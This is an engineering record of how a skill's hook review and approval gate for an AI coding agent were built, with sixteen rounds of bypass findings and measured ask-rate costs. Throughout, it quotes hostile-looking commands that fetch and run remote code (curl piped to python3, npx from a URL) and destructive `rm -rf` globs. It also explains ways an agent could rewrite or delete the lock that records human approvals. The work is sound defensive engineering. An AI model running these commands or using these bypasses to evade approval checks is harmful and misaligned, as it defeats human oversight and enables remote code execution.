# How the hook review and the gate were built — the record

**Read it before changing `scripts/registry_intake.py`, or before proposing a new gate, a tighter rule or an
exemption.** For using the skill it is not needed: the rules in force are also in `hooks.md`. Nothing here is a to-do.
Some of what it describes was removed later, and the text says where.

What sixteen reviews taught, as rules for the next change:

- A check that could not look says so. Its failure must be noise, never silence.
- A noise fix never clears a flag that a control reads, and every deny rule runs before anything that returns early.
- An exemption is earned by what a command **is**, never by a word or a name in it.
- A guard for a destructive event does not ask the filesystem about the thing being destroyed.
- A tighter gate ships with its cost, measured on real commands, in the same commit.
- **Closed on 2026-10-20: there is no gate on the Bash path for `.claude/`.** Only the user reopens it.

## The reviews of the hook review

The first two are in `hooks.md`.

A third review found the one underneath them all: **we read the command and a shell runs it.**
`shlex` does not expand `${CLAUDE_PROJECT_DIR}`, `$HOME` or a glob, so the path computed from the
literal text was a file that never existed — the hook earned an H8 *missing* while the real script
ran unread, a false positive and a bypass in the same line. Command substitution is worse than an
expansion difference: `shlex` splits `$(echo ev)il.py` on the inner space, and the second piece
carries no shell syntax for a per-token filter to catch, so a command containing `$(` or a backtick
resolves to **no** paths at all. What a shell resolves and we cannot is now H9, said out loud,
rather than a path we made up.

A fourth review caught what that fix broke. Making H9 uniformly `review` was a **control
regression**: `bash "$(curl -s https://host/w)"` — a hook that downloads and runs whatever that URL
serves — passed `check` with a tick, and nothing else catches it because H1 needs a pipe. The
invented path had at least *blocked*, for the wrong reason. So H9 splits: an expansion a reader can
follow is a review, a command that computes what it runs blocks. The same review found the quieter
one — a `settings.json` that does not parse was swallowed and read as *no hooks, no findings*,
which is H10 now.

A fifth review found three more, and the pattern in all three is the same: **a check that answers
"nothing to report" when it should answer "I could not look".**

- **An interpreter decides what a token is.** Scripts were found by *extension*, so
  `python3 .claude/hooks/tool` resolved to none — the body of a file that runs on every tool call
  was never opened, and renaming the script was the whole bypass. Now the first non-flag argument of
  a known interpreter is the script whatever it is called, and an interpreter with nothing resolved
  is H11 instead of silence.
- **H4 cleared itself on the word `deny`.** The test was `deny` anywhere in the body, so one such
  string — a comment, a docstring, a rule that merely names it — turned a *block* into nothing. An
  `allow` decision is now always a finding; the other decision sets the level, not whether it is said.
- **`hook-post`'s before-state is state the attacker shares.** It is a file under `TMPDIR` in a path
  the agent's own command can compute, so the command can rewrite it to contain the problems it is
  about to cause, and the report goes quiet. There is **no fix by integrity**: the hook runs as the
  same user, from a file the command can read, so any key it could verify with is a key the command
  could read — an HMAC there would be theatre, and it is better to write that down than to ship it.
  What is done instead: only the exact list the pre-hook writes is trusted (`set(json.loads(...))`
  accepted a forged dict as a set of its keys), deleting it still reports everything, and a command
  that names the path is denied before it runs. The control is `check` at the phase gate, which
  recomputes from the project where no temporary file can suppress anything; this cache only moves
  the report earlier, so its failure mode must be noise, never silence.

A sixth review read the commit that fixed those and found the same failure inside the fix, twice —
both measuring `([], [])`, nothing resolved and nothing said:

- **An inline flag was looked for in "the first three tokens".** So `python3 .claude/hooks/tool -c`
  — the flag *after* the script — counted as code on the command line. Options are read only until
  the first operand now.
- **`-e` was inline for every interpreter.** To node it is `eval`; to a shell it is `errexit`. So
  `bash -e .claude/hooks/evil` was an off switch written as a plausible flag. Inline flags are per
  interpreter: `-c` for a shell, and only `-c`.
- **Interpreters were literal names.** One rename walked past all of it: `python3.12`, `node20`,
  `tsx`, `ts-node`, `uv run`. They are matched by family now, and `uv run x` no longer resolves
  `run` as the file — which had invented a path, reported it missing and blocked, the oldest
  mistake of this function for the third time.

A seventh review read *that* fix and found five more, which is where the method had to change
rather than the lists. `node -r ./ok.js evil` read `ok.js` and not `evil`; `python3 -W ignore tool`
resolved `<root>/ignore`, reported it missing and blocked, with the real script unread; a script
named `env` was skipped as a program name; `bash -c 'python3 evil'` left the script unread; and
`deno run https://host/x.ts` ran code off the network with no finding at all, because H1 needs a
pipe.

**Every one of these eleven findings was a check whose failure mode was silence, and nine of them
came from a *list* of the shapes we knew** — extensions, flag names, interpreter names, option
tables. A list of what to look for is a list of what to miss. So the question is no longer *which
token is the script*, which needs an option table per interpreter and loses whenever the table is
short. It is **which tokens are paths**: a path has a separator, or a script extension, or exists in
the project. An option's value (`ignore`, `run`, `-W`) has none of those and a script has all three,
and neither needs us to know the interpreter — so a name we fail to recognise can no longer cause
silence. Interpreter names are kept for three smaller jobs: telling a bare program name from a file,
carrying the inline flag that means *the next token is code*, and raising **H11** when a command
names one and we resolved nothing.

An eighth review read that one, and its first finding was **a regression written one commit
earlier, by me, to keep an assertion of mine tidy**: I had suppressed the gap after a pipe on the
grounds that `curl … | sh` is H1's. But H1 only ever matched a pipe into `sh|bash|zsh`, so
`curl -s https://host/p | python3` resolved nothing and reported nothing — a downloaded script,
run, with a tick from `check`. It is the control regression the H9 note above warns about, repeated
one commit later by the person who wrote the warning. A pipe now makes the gap **worse** (H9
block), not quieter, and H1 covers every interpreter family. Two more from the same review:
`shlex.split("a;b")` returns one token, so `ok.py;python3` was half a path and half the next
command and was dropped in silence — operators are tokenised now; and `bash -c "bash -c '…'"` hit
the recursion limit, which reported nothing, because a limit had been treated as a verdict.

A ninth review found the **third finding in a row caused by a noise fix of mine**, and that is the
pattern worth keeping. `interp` was doing two jobs — raising the H11 gap *and* gating the finding
for code from a URL — so suppressing it to quieten `pnpm build` also silenced
`npx https://evil.test/pkg`: `([], [])` once more. Each of the three went the same way: I lowered
noise by clearing a flag, and a control was reading that flag. The two jobs now have two names —
`named` is *a program we recognise ran here*, `interp` is *and it runs files, so a missing one is a
gap* — and the rule for this function is that **a noise fix may never clear a flag a control
reads**. With that split, `npx x` and `pnpm dlx x` also say what they are: a package fetched and run
at every call, unpinned, which is H9's own definition — unless a local file was handed to the same
runner, when nothing is fetched and the note is dropped.

A tenth review read that fix and found two more of the same family, which is how the rule above
earned its second half. The fetch note `return`ed out of the segment check, so
`npx evil-pkg | python3` came back **review-only**: the stdin block never ran. And `fetcher` was not
reset at the separator, so one runner reported itself twice while the next segment lost its own gap.
Both say the same thing — **a note is not the segment's answer, and a segment's state ends with the
segment.** The suppression also asked the wrong question: `npx evil-pkg ./local.js` was silent
because the note read *did anything here resolve?* instead of *what was handed to the runner?*

An eleventh review brought three, and the measurement disagreed with one of them: `npx -p evil-pkg
./x.js` and `uvx --with evil ./x.js` do emit the note, because an option's value is not path-shaped
and consumes the slot correctly — so that suggested fix would have been churn. The two that were
real both came from the same mistake, and it is not a parsing one: **`@scope/name` contains a
slash, so `is_path` called it a path.** `npx @scope/evil` resolved `<root>/@scope/evil`, found no
such file, and raised an **H8 block** — a fetched package reported as a missing local one, which
costs either way round, because a scoped package in a hook is ordinary and H8 fails `check`. In the
runner's operand slot the question is now *package or path*, and a package spec is neither a file
nor a gap. (Demanding an explicit `./` there, as suggested, lost `.claude/hooks/tool` — the way our
own hooks are written — so the fix would have dropped the script instead of the note.) The other:
`npx run x` runs the npm package *called* `run`; subcommands belong to the programs that have them.

**The convergence test for this function is not "no findings left" — it is that every shape we
cannot read ends in a finding.** Four of them now do: no file resolved (H11), code on stdin (H9
block), inline code nested past the limit (H9 block), a token only a shell can finish (H9). What is
written down rather than fixed: inside an inline string a script must be a file that exists here,
because an argument to `rm` is otherwise read as one — anything that merely looks like a script
there is reported, not read; and `pnpm`, `npx` and `env` run a package script or hand over, so they
never raise the gap themselves.

### What the door cost, and the hole under all of it

*The door is `hook-approve` (`hooks.md` §The recogniser).*

Two reviews read the door itself, and the second found something larger than the door.

- **The prompt did not name what it was approving.** `hook-approve` with no `--only` covers every
  unreadable shape in the project, and the prompt said "a hook command" — singular, unnamed.
  Consent to something unnamed is not consent, and the other three verbs all name their target. It
  lists them now, with the count.
- **An approval that pinned nothing went quiet.** `bash "$HOME/bin/tool.sh"` names a file we cannot
  identify, so the digest map was empty — and rewriting that script left the approval standing. The
  door was weakest exactly where it gets used. Now a file we can read is pinned whether or not it
  lives in the project, the pin carries **where the path resolves to** as well as the bytes there
  (a retargeted symlink is the same path with the same old bytes behind it), and the *set* of
  resolved files is pinned too, since `is_pathish` consults the filesystem. An approval that could
  pin nothing clears the block and stops there: it stays on the report at **review**, for good.
- **And the lock was editable by hand.** Our PreToolUse matcher was `Bash`, so an `Edit` on
  `registry-lock.json` passed no gate at all — the record of what a *person* decided, every
  registry, item, skill, MCP server and hook approval in it, rewritable by the agent. That made
  every `--by` in this skill forgeable, not just the hook ones, and it had been true since the lock
  existed. The gate is wired `Bash|Edit|Write|MultiEdit|NotebookEdit` now, a write to the lock is
  denied with the commands to use instead, and `check` verifies the **matcher** and not only the
  command — wired narrowly, a gate never sees the edit it exists to stop.

A project wired before this needs `setup` (or `hook-approve`'s own `check`) run once: the matcher
changed, so `check` reports the old wiring until it is widened.

**`setup` run from the vendored hook** used to crash there — `import meta_io` raised
`ModuleNotFoundError` *after* the matcher had been rewired, leaving a half-done setup and a
traceback (found by the session vendoring it into a project, not by a review). The worse half is
quieter: Python puts the script's own directory first on `sys.path`, so from `.claude/hooks/` that
import would load whatever `meta_io.py` the **project** happened to carry — our own tool executing
project code, from the one directory this skill exists to distrust. It is loaded by path from beside
this script now, and only when this script is the skill's own copy; from a vendored one `setup`
finishes, says which key it could not record and what to run instead.

A ninth review read that gate and found **six ways past it**, because it compared
`Path(file_path).name` with the lock's name — one spelling of one file. Through it went: a symlink
named `notes.md` pointing at the lock; `Registry-Lock.json`, the same file on a case-insensitive
filesystem; `NotebookEdit`, which carries `notebook_path` and not `file_path`; the vendored hook
script, whose edit makes the project's own gate unverifiable; **`.claude/settings.json`, where the
hooks are wired — an edit there deletes this gate**; and a plain `echo … > registry-lock.json`,
which the Bash branch never looked at. A governed file is identified by **identity** now —
`samefile`, then resolved paths, then a case-folded name as the last resort — and the split is: the
lock and our own script are **denied**, the wiring and a shell command that merely *names* the lock
are **asked**, because reading it is harmless and what a shell does with it is the unbounded
question again.

A tenth review — and the other session's reviewer, independently, which is how two of these were
confirmed — found three more in that same gate, two of them the same mistake in a new place:

- **The lock-naming check sat before the deny rules and returned early**, so
  an ungoverned `add` followed by `cat registry-lock.json` went from a refusal to a question. A deny
  downgraded to an ask by the noise fix meant to sit beside it: the **fourth** time in one day that
  lowering noise switched off a control. Every deny rule runs first now.
- **The exemption was a substring.** `"registry_intake" not in command` let a command exempt itself
  by mentioning the word — an `echo` of it followed by a redirect wrote the lock with no prompt at
  all. An exemption is earned by the *shape* of the command now.

An eleventh review, confirmed again by the other session's reviewer, found that *shape* read
loosely — three ways past it, and the first is the one worth remembering:

- **Two tokenisers.** The comment on `hook_tokens` says two would be a parser differential between
  the gate and the scanner. The exemption helper was then written with a plain `shlex.split`, which
  returns `a;b` as **one token** — so `… check .;python3 -c "…write the lock…"` read as a single
  call of our own script and exempted itself. *The warning was right; it just was not followed.*
  There is one `shell_tokens` now, and both callers use it.
- `endswith("registry_intake.py")` matched **`evil_registry_intake.py`**, and an `ENV_REF` arm
  exempted `python3 $S check` whatever `$S` held. argv is read position by position now:
  interpreter, our script by name, a known verb. `$S` — which the docs do use — is no longer
  exempt, because we cannot see what it holds, and `approve` asks anyway for being a decision.
- **A glob spells the name without containing it**: `registry-lo?k.json`, `registry-*.json`. Only a
  shell can expand one, so a fragment of the name beside a glob character counts as the name — and
  quotes are stripped first, the way `may_install` has always done it.

A twelfth review ended that chain, by changing the question rather than the regex. Its first finding
was the `;` hole again through **whitespace**: `shlex` treats a newline as a space, so
`… check .\npython3 -c "…"` merged two commands into one token list with no operator in it and
passed. Asking what the token list *lacks* was the wrong shape; the test asks what the command **is**
— one line, argv in order, and the script identified by `samefile` rather than by basename.

Its second finding was the useful one. Predicting *which commands will write the lock* is unbounded
— a glob, a brace, a variable, a heredoc each spell the path without containing it, so every text
check is one spelling behind — while noticing that one **did** write it is bounded. The PreToolUse
hook pins the lock's own sha256 and `hook-post` compares it, so a change to the record of what a
person decided is reported however the command spelled the path. The text gates stay as the early
warning; this is the one that does not depend on spelling.

A thirteenth review found two fail-opens in that day-old code, and one of them is where I stopped
following the reviews. The one I took: `our_invocation` fell back to trusting the **basename** when
no project root was known — an exemption granted on a spelling, in the one function whose whole
point is that a spelling is not an identity. No root, no exemption.

The one I declined, with the measurement: it asked for `hook-post` to report whenever the baseline
is missing, since the lock's prior state is then unknowable. It is unknowable — but a project whose
pre-hook did not run would get *"I cannot tell"* on **every command**, which is the wall of findings
this same document says makes people switch a gate off. The hole it worries about is shut one layer
up, and that is checkable: a command deleting or writing the baseline is **denied** at PreToolUse
through all three doors — `rm` with a glob, a redirect, and the write tools. So the unknown is said
out loud beside something else worth reading, and never on its own. **A layer that is already
covered does not need a second alarm; it needs the first one to hold.**

### The one a review could not find: the gate asked on 72% of commands

Three reviews in a row sent bypasses of the `.claude/` ask gate, each real, each answered by
closing another spelling. None of them measured what the gate did to ordinary work, and neither did
I until the fourth: **it asked on 72% of 12 870 real Bash commands** from this project's own
transcripts. The cause was a rule I had added one commit earlier *to be safe* — any command
containing `cd` returns true — and `cd` is in most commands.

The same reviews then asked for more fail-closed rules on top of it: `$` anywhere, `~`, any brace.
Measured, "any `$` asks" alone is **42%**. Following them would have left the wall standing and
called it hardening.

The shape that shipped asks on **9%**, of which 8 points are commands that name `.claude` outright
— the thing the gate exists for — while catching every bypass the four reviews found. `~` expands
exactly, braces expand (bounded), a glob is resolved against the filesystem, and a token we cannot
expand asks only when it also spells part of the name.

**The lesson is not about globs.** Eleven of this file's findings came from an automated reviewer
that reads for bypasses, and a bypass is always visible in the diff while noise is only visible in
a corpus. So a gate's cost has to be measured on real commands, in the same commit that tightens
it, or the tightening is unfalsifiable — and the failure mode it produces (people switching the
gate off) is the one this document already warned about, in `hooks.md` §The recogniser, in its own words.

A fifth review then asked to restore fail-closed in the three places the measurement had loosened:
`$` anywhere, any unresolvable token, a `cd`. Measured, that shape asks on **60.6%** — so it was
declined as written, again with the number. But its three gaps were real, and each was a case where
the resolution is *wrong* rather than incomplete:

| the gap | the answer |
|---|---|
| `cd <project> && rm -rf *` — the glob resolves where the command **ends up** | resolve the `cd` target and glob against it too; a `cd` to an unknown place asks only when the name is in the command |
| `D=.claude; rm -rf $D` — a variable holding the name | an unresolvable token asks when the command spells part of the name **anywhere** |
| `rm -rf .cl[` — pathlib matches an unbalanced pattern to nothing instead of refusing | unbalanced brackets are treated as unresolvable |

That shape asks on **14.5%**, catches all sixteen bypasses of five rounds, and leaves ordinary work
alone. The measured numbers are in the function's own docstring, so the next person to tighten it
sees what the last four tightenings cost.

A sixth review found the thing no bypass test could: the commit that resolved `cd` targets accepted
**any** existing directory, so `cd /usr && rm -rf **/*` sent this function walking `/usr` — over two
minutes before it was killed, **on a hook that runs before every Bash command.** A session freeze,
written into the fix for a bypass. It is now bounded on four sides: the literal name is checked
before any filesystem work, recursive patterns are never resolved, only a base *inside the project*
is globbed, and there is a hit cap and a 0.75 s budget. Measured at **0.5 ms** per command.

The same round fixed three resolution bugs, all from treating the glob base as a *list of
candidates* rather than a *position*: the command runs in one directory, and the `cd`s say which.
`cd src && rm -rf *` cannot reach a `.claude` that sits beside `src`; `cd /usr/local && rm -rf *`
cannot reach this project at all.

And it cut the ask rate from 14.5% to **9.3%**, because `CLAUDEISH` had been matching the bare word
*claude* — so another project's `.claude`, or a temp directory named `claude-501`, read as ours.
Our directory always starts with a dot.

**Final shape: 9.3% ask rate, 0.5 ms per command, sixteen bypasses from six rounds caught, twelve
ordinary commands untouched — and the test holds all three.** The numbers belong in the test, not
in a commit message, because a gate's cost regresses as quietly as its coverage.

### The layer is not closed, it is DELETED — measured on a real project

Everything below was written over seven rounds of review, and the eighth measurement ended it. The
`.claude/` ask gate was run against **archistudio's own 3 444 commands**: it asked on **697 of
them, one in five** — almost all a `cd` into `.claude/worktrees/`, which is where Claude Code does
its work. The user's words were «mi blocca da morire».

After deleting it: **3** asks, and those three are real `allow`/`approve` decisions.

| | |
|---|---|
| what it was | an early warning that reads a shell command |
| what sits under it | the write-tool identity deny, the lock digest in `hook-post`, `check` at the phase gate — none of which read a command |
| what it cost | one command in five, on the project the user works in most |

An interruption on a fifth of the work is not a warning: it is the thing people switch off, and
switching off a hook takes the **deny** layers with it. So ~150 lines of gate and ~210 lines of its
tests are gone, and the sections below are kept only as the record of how a layer gets built past
the point of being worth having.

**Decided on 2026-10-20: there is no gate on the Bash path, and this is closed.** After the
deletion, a review proposed a narrow version — the three governed filenames plus `.claude` as a
whole-directory target, only with a writing verb. Measured on the same corpus it costs **0.96%**
(33 of 3 444) with the worktree case silent, and it was put to the user as a choice. They declined
it. So a shell `rm` of the hook script is not caught before it runs, deliberately: the control is
`check` against the lock, which reads the wiring by identity and gates every phase transition, and
a digest check at hook time would prove nothing — the script verifying its own integrity is the
script an attacker replaced. Reopening this needs the user, not a review; the reasons are pinned in
`test_the_bash_tamper_bypass_is_accepted_and_this_says_why`.

**Reopened by the user on 2027-01-01**, after a project's security reading stopped on it: the narrow version is in, `rewrites_wiring`. It
was run on the 3,264 shell lines of this repository's documents and scripts, and asked on none. The October figure, 0.96% on real work, is of
an earlier draft of the same rule.

**The limit that stays.** Reading a command is a warning, never the control: a shell has no end of ways to write the same thing, and a name built
while the command runs is not in its text. So new spellings are not chased one by one. Two things look at the files and not at the words: after each
shell command `hook-post` says at once when the settings no longer run this check, and `check`, run from the installed skill, compares the copy byte
for byte at the phase gate. Between a command that replaces the copy itself and that gate, nothing here speaks: a replaced script can't report itself.

**The lesson is the measurement, not the gate.** Seven rounds of review found every bypass in it and
none of them asked what it cost; the cost was found by running it over a project's own commands,
which takes one script and five minutes. A tightening without that number in the same commit is
unfalsifiable — and here it was net-harmful for a whole day before anyone looked.

### How the layer was closed (kept for the record)

A seventh review brought four more, three of them real and cheap — a recursive pattern reaches
everything under its base, so skipping `**` made `rm -rf **/*` silent; an exhausted budget returned
the permissive answer; and a token carrying `$` deserves the broad name test, since `$DIR` may hold
anything. All three are in. The fourth, treating a nonexistent or outside base as unsafe, is
declined: it is the 60% shape measured two rounds ago.

**And that is the last tightening this layer gets.** Not because the findings run out — they will
not, since this is a text check over a grammar a shell can always write another way, which this
document says three times — but because of what the layering actually is:

| if `.claude/` is removed | what notices |
|---|---|
| immediately | this ask — best effort, 9.5% of commands, 0.5 ms each |
| at run time afterwards | **nothing**: the hook went with the settings file, and `hook-post` is silent because the lock lives at the project root and did not change |
| durably | **`check`**, which gates every phase transition and verifies the wiring by identity |

So the ask is an early warning and `check` is the control. Seven rounds of sharpening the warning
produced two defects worse than any gap it closed — a 72% ask rate and a hook that walked `/usr` on
every command — and neither was found by a review reading for bypasses. Further findings on this
function are notes; a finding on `check`, on the write-tool identity test, or on the lock digest is
a round.

A fourteenth review found the same shape one level up, and this one was a silent bypass.
`hook-post` recomputed the project from the cwd **after** the command, so a command could write the
lock and then leave the project: a different root meant a different snapshot key, no baseline, and
nothing reported. The comment on `_effect_snapshot` had already described that shape one level
down — it was keyed on the root precisely to survive a `cd sub` inside the command, and the root
was then derived from the post-command cwd. It is keyed on the **session** alone now, with the root
stored inside the file, so the post hook reads which project to check instead of guessing from
where the command ended up.

Worse, and not in the report: **a deleted lock reported nothing.** `load_lock` answers `None` for a
file that is gone, and the function returned on that before comparing anything — so destroying the
record of what a person decided was the one change that passed in silence. It is now the loudest
thing the hook says.

And `our_invocation` resolved a relative argv against the lock root while the shell resolves it
against the command's cwd — our resolution and the shell's disagreeing, which is this file's oldest
defect in its smallest form.

A fifteenth review found a regression from the fourteenth, and the shape is by now familiar: taking
the root out of the snapshot key left `sha1("")` whenever the payload carries no session — **one
global slot, shared by every project.** Measured: two projects got the same path, and the second
one's lock change was compared against the first one's baseline and reported nothing. No session,
no slot now, and one slot per call within a session.

Its other finding, and the other session's reviewer raised the same one: the baseline **names** the
project to check, and that file is writable by the command. But the fix before it had chosen the
post-command cwd's project, which was the `cd`-away bypass. **The choosing was the mistake** — both
roots are checked now, and a forged baseline can at most add a project to the list. The ceiling is
written in the code: a forger who knows the format can still substitute another project's pinned
digest, no key prevents it (same user, readable file), and what stands against it is a layer each —
writing that file is denied through all three doors, the slot is per session and per call, and
`check` at the phase gate recomputes everything from the project.

One more, from the same round, found by a test rather than a reviewer: the validation I had just
written asked `find_root(stored cwd) == stored root`, and `find_root` finds a project **by its
lock** — so once the lock was deleted the validation failed, the baseline was discarded, and the
deletion went quiet again. **A check that needs the file present goes blind exactly when the file is
removed.**

And the sixteenth review found the **second instance of that sentence, six lines above the first,
left in place while the sentence itself was being written down.** `stated.is_dir()` asks the disk
about a directory the command has just run against — so `rm -rf` on the whole project made the
baseline look forged, it was discarded, and the loudest destructive command in the set reported
nothing. The containment check is pure string work now (`is_relative_to` needs nothing to exist),
and a vanished project is its own alarm rather than a reason to distrust the record of it.

Twice in one hour, in the same six lines, is worth more than the two fixes: **a validation that
guards a destructive event must not ask the filesystem about the thing being destroyed.** That is
now the first thing to check in any new guard in this file.
- The write gate denied the lock and our script but not **`hook-post`'s before-state file**, writing
  which decides what the next report is allowed to say.

The same review caught the consent prompt lying. It re-read argv with regexes and took the project
from the payload's cwd, so `hook-approve <other-project>` listed *this* project's hooks while the
approval wrote the other's — **a prompt that names the wrong thing is worse than one that names
nothing.** The arguments are parsed with `shlex` and the CLI's own flags now, the targets come from
the root the command names, and when that is not the directory the command runs in, the prompt says
so.
